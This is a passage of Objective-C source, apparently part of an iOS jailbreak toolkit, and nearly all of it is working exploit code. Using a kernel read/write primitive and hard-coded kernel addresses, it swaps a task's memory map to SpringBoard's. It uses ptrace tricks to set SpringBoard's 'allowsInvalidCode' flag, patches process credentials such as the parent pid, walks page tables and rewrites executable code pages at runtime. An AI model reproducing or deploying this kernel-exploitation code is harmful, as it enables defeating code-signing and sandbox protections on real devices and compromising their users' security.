        return NO;
    }
    mach_port_t myMach = mach_thread_self();
    uint64_t myThr = 0, space = 0, rawTable = 0;
    if (EPRead(kernel, selfTask + duoOff->task_itk_space, &space, 8)) {
        space = EPNormalizePointer(space);
        if (EPIsKernelPointer(space) &&
            EPRead(kernel, space + duoOff->ipc_space_table, &rawTable, 8)) {
            uint64_t v = rawTable & 0x3ffffffffffULL;
            if ((v & 0x20000000000ULL) == 0 && v) {
                v = (v & ~0x3fffULL & ~0x20000000000ULL) |
                    0x20000000000ULL;
            } else {
                v &= ~0x1fULL;
            }
            uint64_t table = EPNormalizePointer(v);
            if (EPIsKernelPointer(table)) {
                uint64_t entry = table +
                    ((uint64_t)myMach >> 8) * duoOff->ipc_entry_size;
                uint64_t rawPort = 0;
                if (EPRead(kernel, entry + duoOff->ipc_entry_object,
                           &rawPort, 8)) {
                    uint64_t port = EPNormalizePointer(rawPort);
                    uint64_t rawKobj = 0;
                    if (EPIsKernelPointer(port) &&
                        EPRead(kernel, port + duoOff->ipc_port_kobject,
                               &rawKobj, 8)) {
                        myThr = EPNormalizePointer(rawKobj);
                    }
                }
            }
        }
    }
    if (!EPIsKernelPointer(myThr)) {
        if (error) *error = EPError(254, @"self kernel thread not resolved");
        return NO;
    }
    uint64_t lockAddr = 0xfffffe000b855000ULL + kernel.kernelSlide;
    uint64_t msgAddr = lockAddr + 0x20;
    char exe[PATH_MAX] = {0};
    uint32_t exeSize = sizeof(exe);
    (void)_NSGetExecutablePath(exe, &exeSize);
    uint32_t selfPpid = [kernel read32OrZero:selfProc + 0x20];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSPAWN begin selfTask=0x%llx sbMap=0x%llx myThr=0x%llx selfPpid=%u exe=%s",
        (unsigned long long)selfTask, (unsigned long long)sbMap,
        (unsigned long long)myThr, (unsigned)selfPpid, exe]);

    EPSpawnPatchCtx ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.targetThread = myThr;
    ctx.lockAddr = lockAddr;
    ctx.msgAddr = msgAddr;
    ctx.slide = kernel.kernelSlide;
    ctx.sbMap = sbMap;
    ctx.kernLo = 0xfffffe000aff48a0ULL + kernel.kernelSlide;
    ctx.kernHi = 0xfffffe000aff5400ULL + kernel.kernelSlide;
    ctx.postLo = 0xfffffe000aff4cc0ULL + kernel.kernelSlide;
    ctx.postHi = 0xfffffe000aff5030ULL + kernel.kernelSlide;
    ctx.loadMachLr = 0xfffffe000aff4bd8ULL + kernel.kernelSlide;
    ctx.allprocAddr = [TCProcess.shared allprocAddress];
    ctx.selfProc = selfProc;
    ctx.selfPid = (uint32_t)getpid();
    int scrubbed = EPSpawnScrubStale(kernel, &ctx);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSPAWN scrub staleSandboxSlots=%d allproc=0x%llx",
        scrubbed, (unsigned long long)ctx.allprocAddr]);

    uint64_t lw0 = 0, m0 = 0;
    BOOL armed = EPSpawnArmLock(kernel, lockAddr, &lw0, &m0);
    ctx.msgAddr = msgAddr;
    pthread_t helper;
    int pr = pthread_create(&helper, NULL, EPSpawnPatchHelper, &ctx);
    if (pr != 0) {
        EPSpawnClearLock(kernel, &ctx);
        if (error) *error = EPError(255, @"spawn helper create failed");
        return NO;
    }
    while (!ctx.ready) usleep(500);
    ctx.go = 1;
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    posix_spawnattr_setflags(&attr, 0x0080 /* POSIX_SPAWN_START_SUSPENDED */);
    char *spawnArgs[3] = { exe, (char *)"--tc-dummy-child", NULL };
    pid_t child = 0;
    errno = 0;
    EPMsgbuf spawnSnap = EPMsgbufSnapshot(kernel);
    int sr = posix_spawn(&child, exe, NULL, &attr, spawnArgs,
                         *_NSGetEnviron());
    int sErr = errno;
    posix_spawnattr_destroy(&attr);
    ctx.finished = 1;
    pthread_join(helper, NULL);
    EPLogMsgbufDelta(kernel, spawnSnap, @"EPSPAWN_SPAWN");

    /* Restore the child's real parent pid now that the execve hook has run. */
    BOOL ppidRestored = NO;
    if (ctx.ppidPatched && ctx.childProc) {
        uint32_t restore = ctx.selfPid;
        (void)[kernel writeBuffer:ctx.childProc + 0x20
                             input:&restore size:4];
        uint32_t back = 0;
        (void)EPRead(kernel, ctx.childProc + 0x20, &back, 4);
        ppidRestored = (back == restore);
    }

    NSString *lrList = [NSMutableString string];
    for (int i = 0; i < ctx.kernLrCount && i < 16; ++i) {
        uint64_t lr = ctx.kernLrs[i];
        [(NSMutableString *)lrList appendFormat:@"%s0x%llx",
            i ? "," : "", (unsigned long long)(lr - ctx.slide)];
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSPAWN spawn armed=%d sr=%d errno=%d child=%d verdictHit=%d "
        @"distinct=%d slot0=0x%llx slot1=0x%llx hitSlot=0x%llx hitLr=0x%llx "
        @"hitRes=0x%llx->0x%llx wrRes=%d args=0x%llx deny=0x%x->0x%x wrDeny=%d",
        armed, sr, sErr, (int)child, ctx.verdictHit,
        ctx.hitDistinct, (unsigned long long)ctx.hitSlots[0],
        (unsigned long long)ctx.hitSlots[1],
        (unsigned long long)ctx.hitSlot,
        (unsigned long long)(ctx.hitLr - ctx.slide),
        (unsigned long long)ctx.hitRes,
        (unsigned long long)ctx.hitResAfter,
        ctx.hitWroteRes, (unsigned long long)ctx.hitArgs,
        (unsigned)ctx.hitDenyBefore, (unsigned)ctx.hitDenyAfter,
        ctx.hitWroteDeny]);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSPAWN map ppidPatched=%d childProc=0x%llx childPid=%u "
        @"firstHead=0x%llx firstPid=%u firstPpid=%u ppidRestored=%d "
        @"mapPatched=%d mapWrites=%d mapSlot=0x%llx mapLrSlot=0x%llx "
        @"mapLr=0x%llx mapBefore=0x%llx mapAfter=0x%llx "
        @"kernLrSlot=0x%llx kernSp=0x%llx loadSlot=0x%llx imgp=0x%llx "
        @"lastKernLr=0x%llx macRetNZ=%d macRetPatched=%d "
        @"scans=%d fastPolls=%d readFails=%d kernLrs=[%@]",
        ctx.ppidPatched, (unsigned long long)ctx.childProc, ctx.childPid,
        (unsigned long long)ctx.firstHeadProc, ctx.firstHeadProcPid,
        ctx.firstHeadProcPpid, ppidRestored,
        ctx.mapPatched, ctx.mapWrites, (unsigned long long)ctx.mapSlot,
        (unsigned long long)ctx.mapLrSlot,
        (unsigned long long)(ctx.mapLr ? ctx.mapLr - ctx.slide : 0),
        (unsigned long long)ctx.mapBefore,
        (unsigned long long)ctx.mapAfter,
        (unsigned long long)ctx.kernLrSlot,
        (unsigned long long)ctx.kernSp,
        (unsigned long long)ctx.loadSlot,
        (unsigned long long)ctx.imgp,
        (unsigned long long)(ctx.lastKernLr ? ctx.lastKernLr - ctx.slide : 0),
        ctx.macReturnNonzero, ctx.macReturnPatched,
        ctx.scanCount, ctx.fastPolls, ctx.scanReadFails, lrList]);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSPAWN rearm rearmCount=%d unwindMaxWaitMs=%llu waitSlotHigh=0x%llx",
        ctx.rearmCount, (unsigned long long)ctx.unwindMaxWaitMs,
        (unsigned long long)ctx.waitSlotHigh]);

    BOOL sbAllowsOK = NO, sbAllowsBit = NO;
    uint64_t allows = 0;
    BOOL childMapIsSB = NO;
    if (sr == 0 && child > 0) {
        TCProcessInfo *cInfo = nil;
        for (int i = 0; i < 40 && !cInfo; ++i) {
            cInfo = [TCProcess.shared processForPID:child];
            if (!cInfo) usleep(10000);
        }
        uint64_t cProc = cInfo.procAddress;
        uint64_t cTask = cProc ? EPTaskForProc(kernel, cProc, NULL) : 0;
        uint64_t cMapRaw = 0, cMap = 0;
        if (cTask && EPRead(kernel, cTask + EPTaskMapOffset, &cMapRaw, 8))
            cMap = EPNormalizePointer(cMapRaw);
        childMapIsSB = cMap && cMap == sbMap;
        uint32_t cPpid = cProc ? [kernel read32OrZero:cProc + 0x20] : 0;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSPAWN child pid=%d proc=0x%llx task=0x%llx map=0x%llx "
            @"isSB=%d ppid=%u mapRaw=0x%llx",
            (int)child, (unsigned long long)cProc,
            (unsigned long long)cTask, (unsigned long long)cMap,
            childMapIsSB, (unsigned)cPpid, (unsigned long long)cMapRaw]);
        if (childMapIsSB) {
            EPSpawnPatchCtx actx;
            memset(&actx, 0, sizeof(actx));
            actx.targetThread = myThr;
            actx.lockAddr = lockAddr;
            actx.msgAddr = msgAddr;
            actx.slide = kernel.kernelSlide;
            actx.sbMap = sbMap;
            actx.kernLo = ctx.kernLo;
            actx.kernHi = ctx.kernHi;
            actx.postLo = 0;
            actx.postHi = 0;
            actx.selfProc = selfProc;
            actx.selfPid = (uint32_t)getpid();
            uint64_t lw1 = 0, m1 = 0;
            BOOL armed2 = EPSpawnArmLock(kernel, lockAddr, &lw1, &m1);
            pthread_t helper2;
            int pr2 = pthread_create(&helper2, NULL, EPSpawnPatchHelper,
                                     &actx);
            errno = 0;
            int ar = -999;
            if (pr2 == 0) {
                while (!actx.ready) usleep(500);
                actx.go = 1;
                ar = ptrace(14 /* PT_ATTACHEXC */, child, NULL, 0);
                int ae = errno;
                actx.finished = 1;
                pthread_join(helper2, NULL);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPSPAWN attach armed=%d ret=%d errno=%d verdictHit=%d "
                    @"hitSlot=0x%llx hitLr=0x%llx",
                    armed2, ar, ae, actx.verdictHit,
                    (unsigned long long)actx.hitSlot,
                    (unsigned long long)(actx.hitLr ? actx.hitLr - ctx.slide : 0)]);
            } else {
                EPSpawnClearLock(kernel, &actx);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPSPAWN attach helper create=%d armed=%d", pr2, armed2]);
            }
        }
        if (childMapIsSB) {
            sbAllowsOK = EPReadProcTXMAllows(kernel, sb.procAddress, &allows);
            sbAllowsBit = sbAllowsOK && (allows & 1);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSPAWN SpringBoard allowsOK=%d allows=0x%llx bit0=%d",
                sbAllowsOK, (unsigned long long)allows, sbAllowsBit]);
        }
        if (!childMapIsSB) {
            kill(child, SIGKILL);
            (void)waitpid(child, NULL, WNOHANG);
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSPAWN child kept alive: task->map is SpringBoard vm_map; "
                @"terminal would terminate the shared map"]);
        }
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"spawn sr=%d child=%d verdict=%d ppidPatch=%d mapPatch=%d childMapSB=%d sbAllows=0x%llx",
        sr, (int)child, ctx.verdictHit, ctx.ppidPatched, ctx.mapPatched,
        childMapIsSB, (unsigned long long)allows];
    if (!childMapIsSB || !sbAllowsBit) {
        if (error) *error = EPError(256, [NSString stringWithFormat:
            @"spawn-map attach did not set SpringBoard allows "
            @"(sr=%d child=%d childMapSB=%d allows=0x%llx)",
            sr, (int)child, childMapIsSB, (unsigned long long)allows]);
        return NO;
    }
    return YES;
}

BOOL TCExecSelfTraceAttachProbe(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(201, @"KRW is not ready");
        return NO;
    }
    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!selfInfo.procAddress || !sb.procAddress) {
        if (error) *error = EPError(202, @"proc lookup failed");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *duoOff =
        KRWDuoRemoteCallOffsetsForCurrentTarget();
    if (!duoOff) {
        if (error) *error = EPError(203, @"duo offsets unavailable");
        return NO;
    }
    uint64_t selfProc = selfInfo.procAddress, sbProc = sb.procAddress;
    uint64_t selfTask = EPTaskForProc(kernel, selfProc, NULL);
    uint64_t selfMap = selfTask ? EPMapForTask(kernel, selfTask) : 0;
    uint64_t sbTask = EPTaskForProc(kernel, sbProc, NULL);
    uint64_t sbMap = sbTask ? EPMapForTask(kernel, sbTask) : 0;
    if (!selfTask || !selfMap || !sbTask || !sbMap) {
        if (error) *error = EPError(204, @"task/map resolution failed");
        return NO;
    }
    if (!gEPLFlagOffset) (void)EPEnsureLPPWait(kernel, selfProc);
    uint32_t lflagOff = gEPLFlagOffset;
    if (!lflagOff) {
        if (error) *error = EPError(205, @"lflag offset unknown");
        return NO;
    }
    /* Resolve our own kernel thread via mach_thread_self -> ipc port. */
    mach_port_t myMach = mach_thread_self();
    uint64_t myThr = 0, space = 0, rawTable = 0;
    if (EPRead(kernel, selfTask + duoOff->task_itk_space, &space, 8)) {
        space = EPNormalizePointer(space);
        if (EPIsKernelPointer(space) &&
            EPRead(kernel, space + duoOff->ipc_space_table, &rawTable, 8)) {
            uint64_t v = rawTable & 0x3ffffffffffULL;
            if ((v & 0x20000000000ULL) == 0 && v) {
                v = (v & ~0x3fffULL & ~0x20000000000ULL) |
                    0x20000000000ULL;
            } else {
                v &= ~0x1fULL;
            }
            uint64_t table = EPNormalizePointer(v);
            if (EPIsKernelPointer(table)) {
                uint64_t entry = table +
                    ((uint64_t)myMach >> 8) * duoOff->ipc_entry_size;
                uint64_t rawPort = 0;
                if (EPRead(kernel, entry + duoOff->ipc_entry_object,
                           &rawPort, 8)) {
                    uint64_t port = EPNormalizePointer(rawPort);
                    uint64_t rawKobj = 0;
                    if (EPIsKernelPointer(port) &&
                        EPRead(kernel, port + duoOff->ipc_port_kobject,
                               &rawKobj, 8)) {
                        myThr = EPNormalizePointer(rawKobj);
                    }
                }
            }
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSELF begin myMach=%u myThr=0x%llx selfProc=0x%llx selfTask=0x%llx "
        @"selfMap=0x%llx sbMap=0x%llx",
        (unsigned)myMach, (unsigned long long)myThr,
        (unsigned long long)selfProc, (unsigned long long)selfTask,
        (unsigned long long)selfMap, (unsigned long long)sbMap]);
    if (!EPIsKernelPointer(myThr)) {
        if (error) *error = EPError(206, @"self kernel thread not resolved");
        return NO;
    }
    uint64_t lockAddr = 0xfffffe000b855000ULL + kernel.kernelSlide;
    uint64_t msgAddr = lockAddr + 0x20;

    /* The helper must be created before task->map is redirected, so its
     * thread->map is our own address space. */
    EPTraceOpen();
    ssize_t pw = EPTrace("main begin fd=%d\n", gEPTraceFd);
    int pe = errno;
    int pfs = fsync(gEPTraceFd);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE probe write=%zd errno=%d fsync=%d fd=%d",
        pw, pe, pfs, gEPTraceFd]);
    TCTweakCoreWatcherLog(@"EPSTRACE main helper-create");
    EPSelfStackCtx ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.targetThread = myThr;
    ctx.lockAddr = lockAddr;
    ctx.msgAddr = msgAddr;
    ctx.slide = kernel.kernelSlide;
    pthread_t helper;
    int pr = pthread_create(&helper, NULL, EPSelfStackHelper, &ctx);
    if (pr != 0) {
        if (error) *error = EPError(208, @"helper pthread_create failed");
        return NO;
    }
    EPTrace("main helper created pr=%d\n", pr);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE main helper created pr=%d", pr]);
    for (int i = 0; i < 2000 && !ctx.ready; ++i) usleep(1000);
    EPTrace("main helper ready=%d\n", ctx.ready);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE main helper ready=%d", ctx.ready]);
    if (!ctx.ready) {
        ctx.finished = 1;
        pthread_join(helper, NULL);
        if (error) *error = EPError(208, @"helper did not start");
        return NO;
    }

    uint64_t zero = 0;
    uint32_t lw = [kernel read32OrZero:lockAddr + 8];
    uint32_t nw = lw | 0x00410000u;
    (void)[kernel writeBuffer:msgAddr input:&zero size:8];
    BOOL lwrote = [kernel writeBuffer:lockAddr + 8 input:&nw size:4];
    uint32_t lback = [kernel read32OrZero:lockAddr + 8];
    EPTrace("main lock armed lw=0x%x nw=0x%x back=0x%x\n", lw, nw, lback);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE main lock armed lw=0x%x nw=0x%x back=0x%x swapPending",
        lw, nw, lback]);
    uint32_t lfBefore = [kernel read32OrZero:selfProc + lflagOff];
    /* Arm the helper before touching task->map (all threads it creates now
     * inherit our own map through thread->map). */
    ctx.go = 1;
    for (volatile int spin = 0; spin < 500000; ++spin) { }
    /* The map swap is the last KRW operation before the syscall: no
     * filesystem or KRW round-trips run while task->map is SpringBoard's. */
    EPTrace("M pre-swap lf=0x%x\n", lfBefore);
    BOOL sw = [kernel writeBuffer:selfTask + EPTaskMapOffset
                            input:&sbMap size:8];
    EPTrace("M swap returned sw=%d\n", sw);
    errno = 0;
    int tr = ptrace(0 /* PT_TRACE_ME */, 0, NULL, 0);
    int te = errno;
    EPTrace("M ptrace returned tr=%d errno=%d\n", tr, te);
    BOOL rw = [kernel writeBuffer:selfTask + EPTaskMapOffset
                            input:&selfMap size:8];
    EPTrace("M restore returned rw=%d\n", rw);
    uint64_t mapAfter = 0;
    (void)EPRead(kernel, selfTask + EPTaskMapOffset, &mapAfter, 8);
    rw = rw && mapAfter == selfMap;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE main swap=%d ptrace=%d errno=%d mapRestored=%d",
        sw, tr, te, rw]);
    ctx.finished = 1;
    pthread_join(helper, NULL);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSTRACE main joined patched=%d attempts=%u",
        ctx.patched, ctx.attempts]);
    uint64_t allows = 0;
    BOOL allowsOK = EPReadProcTXMAllows(kernel, sbProc, &allows);
    uint32_t lfNow = [kernel read32OrZero:selfProc + lflagOff];
    uint32_t lfClear = lfNow & ~(EP_P_LPPWAIT | EP_P_LTRACED |
                                 EP_P_LSIGEXC);
    if (lfClear != lfNow)
        (void)[kernel writeBuffer:selfProc + lflagOff input:&lfClear size:4];
    uint32_t lfFinal = [kernel read32OrZero:selfProc + lflagOff];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSELF lock lw=0x%x nw=0x%x wrote=%d back=0x%x swap=%d", lw, nw,
        lwrote, lback, sw]);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSELF result ptrace=%d errno=%d patched=%d attempts=%u "
        @"hitIdx=%d lrRaw=0x%llx slot=0x%llx ksp=0x%llx "
        @"res=0x%llx->0x%llx wroteRes=%d args=0x%llx deny=0x%llx->0x%llx wroteDeny=%d",
        tr, te, ctx.patched, ctx.attempts, ctx.hitWhich,
        (unsigned long long)ctx.hitLrRaw, (unsigned long long)ctx.hitSlot,
        (unsigned long long)ctx.hitKsp, (unsigned long long)ctx.hitResBefore,
        (unsigned long long)ctx.hitResAfter, ctx.hitWroteRes,
        (unsigned long long)ctx.hitArgs, (unsigned long long)ctx.hitDenyBefore,
        (unsigned long long)ctx.hitDenyAfter, ctx.hitWroteDeny]);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSELF done lfBefore=0x%x lfNow=0x%x lfFinal=0x%x mapRestored=%d "
        @"sbAllows=0x%llx bit0=%llu",
        lfBefore, lfNow, lfFinal, rw,
        (unsigned long long)allows, (unsigned long long)(allows & 1)]);
    if (!rw) {
        if (error) *error = EPError(209, @"task->map restore failed");
        return NO;
    }
    if (!allowsOK || (allows & 1) == 0) {
        if (error) *error = EPError(210, [NSString stringWithFormat:
            @"SpringBoard allowsInvalidCode not set (ptrace=%d errno=%d allows=0x%llx)",
            tr, te, (unsigned long long)allows]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"selfTrace=%d sbAllows=0x%llx patched=%d",
        tr, (unsigned long long)allows, ctx.patched];
    return YES;
}

static void *EPExceptionWaiterThread(void *arg) {
    mach_port_t port = (mach_port_t)(uintptr_t)arg;
    for (int i = 0; i < 200; ++i) {
        uint8_t buf[2048] = {0};
        mach_msg_header_t *h = (mach_msg_header_t *)buf;
        kern_return_t kr = mach_msg(h, MACH_RCV_MSG | MACH_RCV_TIMEOUT,
                                    0, sizeof(buf), port, 4000,
                                    MACH_PORT_NULL);
        if (kr != KERN_SUCCESS) {
            if (kr == MACH_RCV_TIMED_OUT) continue;
            usleep(10000);
            continue;
        }
        uint32_t *w = (uint32_t *)(h + 1);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPEXC received msg_id=0x%x size=%u w0=0x%x w1=0x%x w2=0x%x w3=0x%x (thread parked, no reply)",
            h->msgh_id, h->msgh_size, w[0], w[1], w[2], w[3]]);
        /* Deliberately do not reply: the faulting thread stays parked in
         * exception, keeping the process alive for diagnosis. */
    }
    return NULL;
}

typedef struct {
    uint64_t pa;
    uint64_t va;
    uint32_t pages;
} EPPhysRange;

static int gEPPhysCount = 0;
static EPPhysRange gEPPhys[16];
static uint64_t gEPPhysSlide = 0;

static void EPPhysLoad(TCKernel *kernel) {
    if (gEPPhysCount > 0 && gEPPhysSlide == kernel.kernelSlide) return;
    gEPPhysCount = 0;
    gEPPhysSlide = kernel.kernelSlide;
    uint64_t slide = kernel.kernelSlide;
    uint8_t enabled = 0;
    uint64_t countPtrRaw = 0, tablePtrRaw = 0;
    if (!EPRead(kernel, 0xfffffe0007e9b4d8ULL + slide, &enabled, 1) ||
        !EPRead(kernel, 0xfffffe0007e9b4e0ULL + slide, &countPtrRaw, 8) ||
        !EPRead(kernel, 0xfffffe0007e9b4e8ULL + slide, &tablePtrRaw, 8) ||
        !enabled) {
        TCTweakCoreWatcherLog(@"EPTP ptov globals unreadable");
        return;
    }
    uint64_t countPtr = EPNormalizePointer(countPtrRaw);
    uint64_t tablePtr = EPNormalizePointer(tablePtrRaw);
    if (!EPIsKernelPointer(countPtr) || !EPIsKernelPointer(tablePtr)) {
        TCTweakCoreWatcherLog(@"EPTP ptov pointers invalid");
        return;
    }
    uint32_t count = 0;
    if (!EPRead(kernel, countPtr, &count, 4) || count == 0 || count > 16) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP ptov count invalid %u", count]);
        return;
    }
    for (uint32_t i = 0; i < count; ++i) {
        uint8_t raw[0x18] = {0};
        if (!EPRead(kernel, tablePtr + (uint64_t)i * 0x18, raw, sizeof(raw)))
            break;
        uint64_t pa = 0, va = 0;
        uint32_t pages = 0;
        memcpy(&pa, raw, 8);
        memcpy(&va, raw + 8, 8);
        memcpy(&pages, raw + 16, 4);
        gEPPhys[gEPPhysCount].pa = pa;
        gEPPhys[gEPPhysCount].va = va;
        gEPPhys[gEPPhysCount].pages = pages;
        gEPPhysCount++;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTP ptov loaded ranges=%d", gEPPhysCount]);
}

static uint64_t EPPhysToVA(TCKernel *kernel, uint64_t pa) {
    EPPhysLoad(kernel);
    for (int i = 0; i < gEPPhysCount; ++i) {
        uint64_t span = (uint64_t)gEPPhys[i].pages << 14;
        if (pa >= gEPPhys[i].pa && pa < gEPPhys[i].pa + span) {
            return gEPPhys[i].va + (pa - gEPPhys[i].pa);
        }
    }
    return 0;
}

static BOOL EPUserVAToPA(TCKernel *kernel, uint64_t pmap, uint64_t va,
                         uint64_t *paOut, uint64_t *leafOut) {
    if (!pmap || !paOut) return NO;
    uint64_t tteRaw = 0, ttep = 0;
    if (!EPRead(kernel, pmap, &tteRaw, 8) ||
        !EPRead(kernel, pmap + 8, &ttep, 8)) {
        TCTweakCoreWatcherLog(@"EPTP pmap tte/ttep unreadable");
        return NO;
    }
    uint64_t rootVA = EPNormalizePointer(tteRaw);
    if (!EPIsKernelPointer(rootVA)) {
        rootVA = EPPhysToVA(kernel, ttep & 0x0000ffffffffc000ULL);
    }
    if (!EPIsKernelPointer(rootVA)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP no user root tteRaw=0x%llx ttep=0x%llx",
            (unsigned long long)tteRaw, (unsigned long long)ttep]);
        return NO;
    }
    uint64_t l2 = (va >> 25) & 0x7ffULL;
    uint64_t l3 = (va >> 14) & 0x7ffULL;
    uint64_t idx6 = (va >> 36) & 0x3fULL;
    uint64_t idx11 = (va >> 36) & 0x7ffULL;
    uint64_t candidates[2] = { idx6, idx11 };
    uint64_t e1 = 0;
    BOOL haveE1 = NO;
    for (int i = 0; i < 2; ++i) {
        if (i == 1 && candidates[1] == candidates[0]) break;
        uint64_t entry = 0;
        if (!EPRead(kernel, rootVA + candidates[i] * 8, &entry, 8)) continue;
        if ((entry & 3) == 1 || (entry & 3) == 3) {
            e1 = entry;
            haveE1 = YES;
            break;
        }
    }
    if (!haveE1) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP l1 missing rootVA=0x%llx va=0x%llx",
            (unsigned long long)rootVA, (unsigned long long)va]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTP l1=0x%llx rootVA=0x%llx", (unsigned long long)e1,
        (unsigned long long)rootVA]);
    if ((e1 & 3) == 1) {
        *paOut = (e1 & 0x0000fff000000000ULL) | (va & ((1ULL << 36) - 1));
        if (leafOut) *leafOut = e1;
        return YES;
    }
    uint64_t t2 = EPPhysToVA(kernel, e1 & 0x0000ffffffffc000ULL);
    uint64_t e2 = 0;
    if (!t2 || !EPRead(kernel, t2 + l2 * 8, &e2, 8)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP l2 table missing t2=0x%llx", (unsigned long long)t2]);
        return NO;
    }
    if ((e2 & 3) == 1) {
        *paOut = (e2 & 0x0000fffffe000000ULL) | (va & ((1ULL << 25) - 1));
        if (leafOut) *leafOut = e2;
        return YES;
    }
    if ((e2 & 3) != 3) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP l2 invalid e2=0x%llx", (unsigned long long)e2]);
        return NO;
    }
    uint64_t t3 = EPPhysToVA(kernel, e2 & 0x0000ffffffffc000ULL);
    uint64_t e3 = 0;
    if (!t3 || !EPRead(kernel, t3 + l3 * 8, &e3, 8)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP l3 table missing t3=0x%llx", (unsigned long long)t3]);
        return NO;
    }
    if ((e3 & 3) != 3) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP l3 invalid e3=0x%llx", (unsigned long long)e3]);
        return NO;
    }
    *paOut = (e3 & 0x0000ffffffffc000ULL) | (va & 0x3fffULL);
    if (leafOut) *leafOut = e3;
    return YES;
}

extern void sys_icache_invalidate(void *start, size_t len);

__attribute__((noinline, used))
static uint32_t EPTextPatchTarget(void) {
    return 0x1111u;
}

static BOOL EPTextPatchProbe(TCKernel *kernel, uint64_t selfProc) {
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, selfProc, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    uint64_t pmapRaw = 0, pmap = 0;
    if (map) (void)EPRead(kernel, map + 0x58, &pmapRaw, 8);
    pmap = EPNormalizePointer(pmapRaw);
    uint32_t before = EPTextPatchTarget();
    uint64_t fn = (uint64_t)(uintptr_t)&EPTextPatchTarget;
    uint64_t pageVA = fn & ~0x3fffULL;
    uint64_t pa = 0, leaf = 0;
    BOOL walkOK = pmap && EPIsKernelPointer(pmap) &&
        EPUserVAToPA(kernel, pmap, pageVA, &pa, &leaf);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTP target fn=0x%llx page=0x%llx before=0x%x pmap=0x%llx walkOK=%d pa=0x%llx leaf=0x%llx",
        (unsigned long long)fn, (unsigned long long)pageVA, before,
        (unsigned long long)pmap, walkOK, (unsigned long long)pa,
        (unsigned long long)leaf]);
    if (!walkOK) return NO;
    uint64_t pagePA = pa & ~0x3fffULL;
    uint64_t alias = EPPhysToVA(kernel, pagePA);
    if (!alias) {
        TCTweakCoreWatcherLog(@"EPTP physmap alias missing");
        return NO;
    }
    uint64_t aliasPTE = 0;
    BOOL pteOK = EPKernelLeafInfo(kernel, alias, &aliasPTE);
    BOOL aliasWritable = pteOK && ((aliasPTE >> 7) & 1) == 0;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTP alias=0x%llx pteOK=%d aliasPTE=0x%llx writable=%d",
        (unsigned long long)alias, pteOK, (unsigned long long)aliasPTE,
        aliasWritable]);
    if (!aliasWritable) return NO;
    uint64_t target = alias + (fn - pageVA);
    uint32_t orig[2] = {0};
    if (!EPRead(kernel, target, orig, 8)) {
        TCTweakCoreWatcherLog(@"EPTP original bytes unreadable");
        return NO;
    }
    uint32_t patch[2] = {0x528266E0u /* movz w0,#0x1337 */, 0xD65F03C0u /* ret */};
    BOOL wrote = [kernel writeBuffer:target input:patch size:8];
    uint32_t back[2] = {0};
    (void)EPRead(kernel, target, back, 8);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTP write wrote=%d back=0x%08x%08x orig=0x%08x%08x",
        wrote, back[0], back[1], orig[0], orig[1]]);
    BOOL patched = wrote && back[0] == patch[0] && back[1] == patch[1];
    uint32_t result = before;
    if (patched) {
        sys_icache_invalidate((void *)(uintptr_t)fn, 16);
        result = EPTextPatchTarget();
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP call patched result=0x%x", result]);
        (void)[kernel writeBuffer:target input:orig size:8];
        uint32_t reverted[2] = {0};
        (void)EPRead(kernel, target, reverted, 8);
        sys_icache_invalidate((void *)(uintptr_t)fn, 16);
        uint32_t afterRestore = EPTextPatchTarget();
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP restore reverted=0x%08x%08x afterCall=0x%x",
            reverted[0], reverted[1], afterRestore]);
        return result == 0x1337u && afterRestore == before;
    }
    return NO;
}

static void EPScanTrapMaskCandidates(TCKernel *kernel);
static BOOL EPSandboxDiffProbe(TCKernel *kernel);

